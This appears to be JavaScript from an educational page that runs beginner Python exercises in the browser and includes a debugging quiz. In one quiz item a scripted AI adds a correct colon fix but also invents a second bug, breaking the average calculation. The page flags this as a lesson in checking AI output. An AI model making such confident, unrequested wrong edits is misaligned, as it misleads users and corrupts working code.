    if (!loading) loading = (async () => {
      status && status('Loading Python (about 10 MB, once per visit)…');
      if (!window.loadPyodide) await new Promise((res, rej) => { const s = document.createElement('script'); s.src = 'https://cdn.jsdelivr.net/pyodide/v0.26.4/full/pyodide.js'; s.onload = res; s.onerror = () => rej(new Error('Could not load Python. Check the connection and reload.')); document.head.appendChild(s); });
      p = await loadPyodide({ indexURL: 'https://cdn.jsdelivr.net/pyodide/v0.26.4/full/' });
      p.globals.set('AIR_CSV', PY.AIR_CSV); p.globals.set('IPL_CSV', PY.IPL_CSV);
      status && status(''); return p;
    })();
    return loading;
  }
  return { get, AIR_CSV: `month,aqi\nJan,168\nFeb,151\nMar,132\nApr,118\nMay,109\nJun,88\nJul,71\nAug,69\nSep,84\nOct,121\nNov,189\nDec,201`, IPL_CSV: `team,won,lost\nCSK,9,5\nMI,8,6\nRCB,7,7\nKKR,10,4\nSRH,6,8` };
})();

Widgets['pyrun'] = function (root, ctx, key) {
  const STARTERS = {
    b7: `# My marks: change these to yours\nmarks = [72, 58, 91, 64, 80]\n\ntotal = 0\nfor m in marks:\n    total = total + m\n\naverage = total / len(marks)\nprint("Subjects:", len(marks))\nprint("Average:", average)\nprint("Highest:", max(marks))`,
    b8: `# Loops do the boring part\nfor n in range(1, 11):\n    print(7, "x", n, "=", 7 * n)\n\nscores = [45, 80, 59, 92, 38, 61, 70, 55, 88, 49]\nlow = []\nfor s in scores:\n    if s < 60:\n        low.append(s)\nprint("Under 60:", low, "->", len(low), "of", len(scores))`,
    b9: `# Chennai air quality by month (AQI; lower is better). AIR_CSV is loaded for you.\nimport csv, io\nrows = list(csv.DictReader(io.StringIO(AIR_CSV)))\nmonths = [r["month"] for r in rows]\naqi = [int(r["aqi"]) for r in rows]\n\nworst = months[aqi.index(max(aqi))]\nbest = months[aqi.index(min(aqi))]\nprint("Worst month:", worst, max(aqi))\nprint("Best month:", best, min(aqi))\n\nfrom js import chart\nchart(aqi, months, "AQI by month")`,
    b10: `# A tiny tool: unit converter. Change the numbers, run, then make it yours.\ndef km_to_miles(km):\n    return km * 0.621\n\ndef celsius_to_f(c):\n    return c * 9 / 5 + 32\n\nfor km in [1, 5, 10, 42.2]:\n    print(km, "km =", round(km_to_miles(km), 2), "miles")\n\nprint("37 C =", celsius_to_f(37), "F")`,
    blank: `print("Hello from Python")`,
  };
  root.innerHTML = `<div class="widget py"><div class="controls" style="grid-template-columns:1fr">
    <div class="row spread"><span class="small" style="opacity:.75">Python runs here in your browser. Nothing is installed; nothing leaves this page.</span><div class="row"><button class="secondary reset">Reset</button><button class="run">Run ▶</button></div></div>
    <textarea class="pycode" spellcheck="false">${(STARTERS[key] || STARTERS.blank).replace(/</g, '&lt;')}</textarea>
    <div class="status small" style="opacity:.75"></div>
    <pre class="out"></pre><canvas class="pychart" height="200" style="display:none;height:200px"></canvas></div></div>`;
  const code = root.querySelector('.pycode'), out = root.querySelector('.out'), status = root.querySelector('.status'), cv = root.querySelector('.pychart');
  code.addEventListener('keydown', e => { if (e.key === 'Tab') { e.preventDefault(); const s = code.selectionStart; code.value = code.value.slice(0, s) + '    ' + code.value.slice(code.selectionEnd); code.selectionStart = code.selectionEnd = s + 4; } });
  window.chart = (values, labels, title) => {
    values = Array.from(values); labels = Array.from(labels || []); cv.style.display = ''; const c = cv.getContext('2d'); const W = cv.clientWidth || 600; cv.width = W * devicePixelRatio; cv.height = 200 * devicePixelRatio; c.setTransform(devicePixelRatio, 0, 0, devicePixelRatio, 0, 0);
    c.fillStyle = '#1b1e2a'; c.fillRect(0, 0, W, 200); const max = Math.max(...values) || 1, bw = (W - 40) / values.length;
    values.forEach((v, i) => { const h = 140 * v / max; c.fillStyle = v === max ? '#f59e0b' : '#8b85ff'; c.fillRect(20 + i * bw + 4, 170 - h, bw - 8, h); c.fillStyle = '#fff'; c.font = '11px system-ui'; c.textAlign = 'center'; c.fillText(labels[i] ?? i, 20 + i * bw + bw / 2, 186); c.fillText(v, 20 + i * bw + bw / 2, 164 - h); });
    if (title) { c.font = '600 13px system-ui'; c.textAlign = 'left'; c.fillText(title, 20, 18); }
  };
  root.querySelector('.reset').onclick = () => { code.value = STARTERS[key] || STARTERS.blank; out.textContent = ''; cv.style.display = 'none'; };
  root.querySelector('.run').onclick = async () => {
    out.textContent = ''; cv.style.display = 'none'; out.classList.remove('err');
    try {
      const py = await PY.get(t => status.textContent = t);
      let buf = ''; py.setStdout({ batched: s => { buf += s + '\n'; out.textContent = buf; } }); py.setStderr({ batched: s => { buf += s + '\n'; out.textContent = buf; } });
      await py.runPythonAsync(code.value); if (!buf) out.textContent = '(no output: nothing was printed)';
      if (window.Stickman) Stickman.react('right');
    } catch (e) {
      const msg = String(e.message || e); const last = msg.trim().split('\n').pop(); out.textContent = msg.includes('Traceback') ? msg.slice(msg.indexOf('Traceback')) : msg; out.classList.add('err');
      status.textContent = 'Read the last line of the error first: ' + last.slice(0, 120); if (window.Stickman) Stickman.react('wrong');
    }
  };
};

/* --- Bug hunt: four broken programs, one AI fix that is wrong --- */
Widgets['bug-hunt'] = function (root) {
  const BUGS = [
    { code: `marks = [72, 58, 91]\ntotal = 0\nfor m in marks\n    total = total + m\nprint(total / 3)`, opts: ['NameError', 'SyntaxError (missing colon)', 'IndexError', 'It runs fine'], a: 1, symptom: 'SyntaxError pointing at line 3', ai: 'The for line needs a colon at the end: `for m in marks:`', fix: `marks = [72, 58, 91]\ntotal = 0\nfor m in marks:\n    total = total + m\nprint(total / 3)`, fixOk: true },
    { code: `scores = [45, 80, 59]\nprint("Average: " + sum(scores) / 3)`, opts: ['TypeError (text + number)', 'ZeroDivisionError', 'SyntaxError', 'It runs fine'], a: 0, symptom: 'TypeError: can only concatenate str (not "float") to str', ai: 'You cannot join text and a number with +. Use a comma in print, or str(): `print("Average:", sum(scores) / 3)`', fix: `scores = [45, 80, 59]\nprint("Average:", sum(scores) / 3)`, fixOk: true },
    { code: `names = ["Asha", "Ravi", "Meera"]\nprint(names[3])`, opts: ['IndexError (no item 3)', 'KeyError', 'NameError', 'Prints Meera'], a: 0, symptom: 'IndexError: list index out of range', ai: 'Lists count from 0, so the last item is names[2]. Use `names[2]` or `names[-1]`.', fix: `names = ["Asha", "Ravi", "Meera"]\nprint(names[-1])`, fixOk: true },
    { code: `temps = [31, 34, 29, 36]\navg = sum(temps) / len(temps)\nif avg > 32:\n    print("Hot week")\nelse\n    print("Fine")`, opts: ['SyntaxError (else needs a colon)', 'TypeError', 'It runs fine', 'NameError'], a: 0, symptom: 'SyntaxError at the else line', ai: 'Add a colon after else. Also, your average is wrong because sum() includes the first element twice; use `avg = sum(temps[1:]) / len(temps)`.', fix: `temps = [31, 34, 29, 36]\navg = sum(temps[1:]) / len(temps)\nif avg > 32:\n    print("Hot week")\nelse:\n    print("Fine")`, fixOk: false, why: 'The colon was the only bug. The AI "fixed" a second problem that did not exist and quietly broke the average (it now ignores the first temperature). Fluent, confident, wrong. The right fix was one character.' },
  ];
  let i = 0, score = 0;
  root.innerHTML = `<div class="widget bh"><div class="controls" style="grid-template-columns:1fr">
    <div class="small" style="opacity:.75">Program <b class="n">1</b> of 4. <b>Predict the error before you run it.</b></div>
    <pre class="code"></pre><div class="row opts"></div><div class="stage"></div></div></div>`;
  const code = root.querySelector('.code'), opts = root.querySelector('.opts'), stage = root.querySelector('.stage');
  async function runPy(src) { try { const py = await PY.get(); let buf = ''; py.setStdout({ batched: s => buf += s + '\n' }); py.setStderr({ batched: s => buf += s + '\n' }); await py.runPythonAsync(src); return { ok: true, out: buf || '(no output)' }; } catch (e) { const m = String(e.message || e); return { ok: false, out: m.includes('Traceback') ? m.slice(m.indexOf('Traceback')) : m }; } }
  function show() {
    const b = BUGS[i]; root.querySelector('.n').textContent = i + 1; code.textContent = b.code; stage.innerHTML = '';
    opts.innerHTML = b.opts.map((o, k) => `<button class="secondary ov" data-k="${k}">${o}</button>`).join('');
    opts.querySelectorAll('.ov').forEach(btn => btn.onclick = async () => {
      opts.querySelectorAll('.ov').forEach(x => x.disabled = true); const right = Number(btn.dataset.k) === b.a; if (right) score++;
      stage.innerHTML = `<div class="small" style="opacity:.75">Running…</div>`; const r = await runPy(b.code);
      stage.innerHTML = `<div>${right ? '<b style="color:#7fd1ae">Predicted right.</b>' : '<b style="color:#ff9a7a">Not that one.</b>'} Here is what Python said:</div><pre class="out err">${r.out.replace(/</g, '&lt;')}</pre>
        <div><b>Describe the symptom to an AI in one sentence</b> (the last line of the error, not your theory):</div><input class="sym" placeholder="e.g. ${b.symptom}">
        <p><button class="askai">Ask the AI</button></p><div class="aiwrap"></div>`;
      if (window.Stickman) Stickman.react(right ? 'right' : 'wrong');
      stage.querySelector('.askai').onclick = () => {
        const w = stage.querySelector('.aiwrap'); w.innerHTML = `<div class="turn ai"><b>AI:</b> ${b.ai.replace(/`([^`]+)`/g, '<code>$1</code>')}</div><pre class="code">${b.fix.replace(/</g, '&lt;')}</pre><div class="row"><button class="apply">Apply the fix and run</button></div><div class="verdict"></div>`;
        w.querySelector('.apply').onclick = async () => {
          const r2 = await runPy(b.fix); const v = w.querySelector('.verdict');
          v.innerHTML = `<pre class="out ${r2.ok ? '' : 'err'}">${r2.out.replace(/</g, '&lt;')}</pre>` + (b.fixOk ? `<div><b style="color:#7fd1ae">Fixed.</b> It ran. Did you check the output makes sense? ${r2.out.trim()}</div>` : `<div><b>It runs. Is it right?</b> The temperatures were 31, 34, 29, 36. What should the average be, and is "${r2.out.trim()}" what you expect? <button class="secondary reveal">Reveal</button></div>`);
          if (!b.fixOk) v.querySelector('.reveal').onclick = () => { v.insertAdjacentHTML('beforeend', `<div class="pattern" style="display:block;margin-top:8px">${b.why}</div>`); if (window.Stickman) Stickman.react('close'); };
          v.insertAdjacentHTML('beforeend', `<p><button class="next secondary">${i < BUGS.length - 1 ? 'Next program' : 'Finish'}</button></p>`);
          v.querySelector('.next').onclick = () => { i++; if (i < BUGS.length) show(); else finish(); };
        };
      };
    });
  }
  function finish() { code.textContent = ''; opts.innerHTML = ''; stage.innerHTML = `<div class="pattern" style="display:block"><b>${score}/4 predicted.</b> The debugging loop: <b>read the last line</b> of the error; <b>describe the symptom</b>, not your theory; <b>apply one fix at a time</b>; <b>test</b> that the output is right, not just that it runs. Program 4 is the lesson: an AI fix can run perfectly and still be wrong. You are the test.</div>`; if (window.Stickman) Stickman.react(score >= 3 ? 'good' : 'bad'); }
  show();
};
